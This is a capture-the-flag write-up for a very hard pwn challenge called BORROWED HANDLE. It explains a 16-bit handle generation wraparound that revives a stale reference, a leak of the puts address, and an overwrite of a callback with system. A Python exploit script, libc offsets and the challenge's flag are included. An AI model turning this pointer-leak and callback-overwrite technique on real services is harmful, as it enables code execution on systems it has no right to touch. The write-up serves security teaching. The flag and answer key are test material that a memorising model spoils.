# BORROWED HANDLE

**Category:** Pwn · **Difficulty:** Very hard · **Points:** 100 · **Author:** Anas

An 8-slot object table hands out handles with a 16-bit generation. Release advances the generation by the object's own length instead of a constant, and references are never removed. Payloads of 1023 bytes add 1024 per release, so 64 releases on slot 1 wrap the generation back to the stale handle's value. The recycled slot then leaks `puts` through the stale reference, `EDIT` overwrites the parcel callback, and `FLUSH` runs `system("cat <flag>")`.

## Challenge

> A native service opens on your instance. It keeps strings and parcels in an 8-slot object table and hands out references; every acquire reply also shows the raw handle, generation included. Objects can be closed, but their references stay in the table forever.
>
> Two quiet design decisions do all the damage: how the generation in the handle advances when an object is released, and what happens to a JNI-style string copy after it is released.
>
> A reference is not the object. It is a rumor about the object.
>
> Category: pwn. Difficulty: very hard.
>
> Flag format: 0xV01D{...}

![The BORROWED HANDLE challenge dialog and instance](assets/borrowed-handle/01-challenge.png)

Handout: `BORROWED HANDLE.zip` with the full source (`service.c`, `art_sim.c`, `harness_stdio.c`) and the exact `libc.so.6` (glibc, x86-64; `puts` at `0x87a00`, `system` at `0x58780`). Instance: `nc borrowed.txtt.xyz 12190`, dynamic tag `_b988c8b2`.

## Solution

### The service

`service.c` keeps `NSLOTS = 8` slots and `NREFS = 1024` references. A handle is `((slot + 1) << 16) | gen`, where `gen` is a 16-bit generation stored in the slot. Strings take the even slots (0, 2, 4, 6), parcels the odd slots (1, 3, 5, 7), and each type has its own 4-entry FIFO queue; a released slot goes to the back of its type's queue.

- `release(handle)`: `gen = (gen + obj.len + 1) & 0xffff`, the object is freed, the slot is pushed to its FIFO.
- `resolve(handle)`: the slot index is `(handle >> 16) - 1`; it returns the pointer only when `slots[slot].gen == (handle & 0xffff)` and `ptr != NULL`.
- References are appended and never reused; a reference keeps its handle after the object is closed, so it becomes a stale alias with the original `serial`.
- `READ` on a stale reference (serial differs from the slot's current serial) dumps the first 16 bytes of whatever object now occupies the slot.
- `EDIT <ref> <n> <hex>` writes 8 to 16 bytes at offset 0 of `resolve(ref.handle)`, with no serial and no type check.
- `FLUSH <ref>` requires a parcel reference, checks `magic == "BORROWED"`, then calls `parcel->cb(cmd)`. `cb` is `puts` by default and `cmd` is `"cat <flag path>"`.

A parcel starts with `cb` (8 bytes), `magic` (8 bytes), `len` (4), padding, then the inline payload. So the stale `READ` gives `puts` and the magic, and `EDIT` can turn `cb` into `system`.

![the service: handle layout, slots, refs, release, resolve and the three commands](assets/borrowed-handle/02-service.png)

### The wrap

The first parcel goes to slot 1 with gen 0, serial 1, handle `0x20000`; its reference is ref 0. With a 1023-byte payload every release adds `len + 1 = 1024` to the slot's generation. One `REL 0` moves gen 0 to 1024 and the parcel queue from `[1,3,5,7]` to `[3,5,7,1]`.

Each round allocates 4 parcels of 1023 bytes (slots 3, 5, 7, 1) and releases all four in order. Every slot gets +1024 and the FIFO comes back as `[3,5,7,1]`, so slot 1 is again the 4th parcel of the next round. After 63 rounds slot 1's generation is `1024 + 63 * 1024 = 65536`, which is 0 modulo 2^16, and the queue is `[3,5,7,1]`.

Four empty parcels now land in slots 3, 5, 7 and 1. The fourth is a new parcel in slot 1 with gen 0, serial 257 and handle `0x20000`, so stale ref 0 (gen 0, serial 1) resolves again and its serial differs. Budget: 257 references of 1024 and 513 command lines in one connection.

![the wrap: REL 0, 63 rounds of four big parcels, four empty parcels, slot 1 at gen 0 again](assets/borrowed-handle/03-wrap.png)

### The chain

`READ 0` answers `DATA: 007a7f7da47e0000424f52524f574544`: the new parcel's `cb` is `puts` at `0x7ea47d7f7a00`, and the next 8 bytes are `BORROWED`. With the provided libc, `puts` offset `0x87a00` gives base `0x7ea47d770000`, and `system = base + 0x58780 = 0x7ea47d7c8780`.

`EDIT 0 8 <system as 8 little-endian bytes>` overwrites the callback. `FLUSH 0` still sees the magic, calls `system("cat /flag/flag.txt")`, and the flag is printed before the `OK` reply.

![the chain: READ leaks puts, EDIT writes system, FLUSH runs the harness command](assets/borrowed-handle/04-chain.png)

The service printed `0xV01D{outer_paint_stores_oak_vine_tilts_terrace}OK` with no newline between the flag and `OK`. The instance's dynamic tag is `_b988c8b2`, so the flag to submit is `0xV01D{outer_paint_stores_oak_vine_tilts_terrace_b988c8b2}`.

![rendered transcript: exploit.py wraps slot 1, leaks puts, edits cb, flushes for the flag](assets/borrowed-handle/05-run.png)

### The script

```python
print("first parcel:", parcel(1023))
if cmd("REL 0") != "OK":
    raise SystemExit("rel 0 failed")
for rnd in range(63):
    refs = [int(parcel(1023).split("r=")[1].split()[0]) for _ in range(4)]
    for i in refs:
        if cmd("REL %d" % i) != "OK":
            raise SystemExit("rel failed")
last = None
for _ in range(4):
    last = parcel(0)
h = int(last.split("h=")[1], 16)
if h != 0x20000:
    raise SystemExit("unexpected handle %#x" % h)
r = cmd("READ 0")
leak = bytes.fromhex(r[6:])
puts = struct.unpack("<Q", leak[:8])[0]
if leak[8:16] != b"BORROWED":
    raise SystemExit("slot 1 is not a parcel")
system = puts - PUTS_OFF + SYSTEM_OFF
cmd("EDIT 0 8 " + struct.pack("<Q", system).hex())
f.write(b"FLUSH 0\n")
```

![exploit.py: the wrap and the chain, annotated](assets/borrowed-handle/06-script.png)

## Flag

```
0xV01D{outer_paint_stores_oak_vine_tilts_terrace_b988c8b2}
```
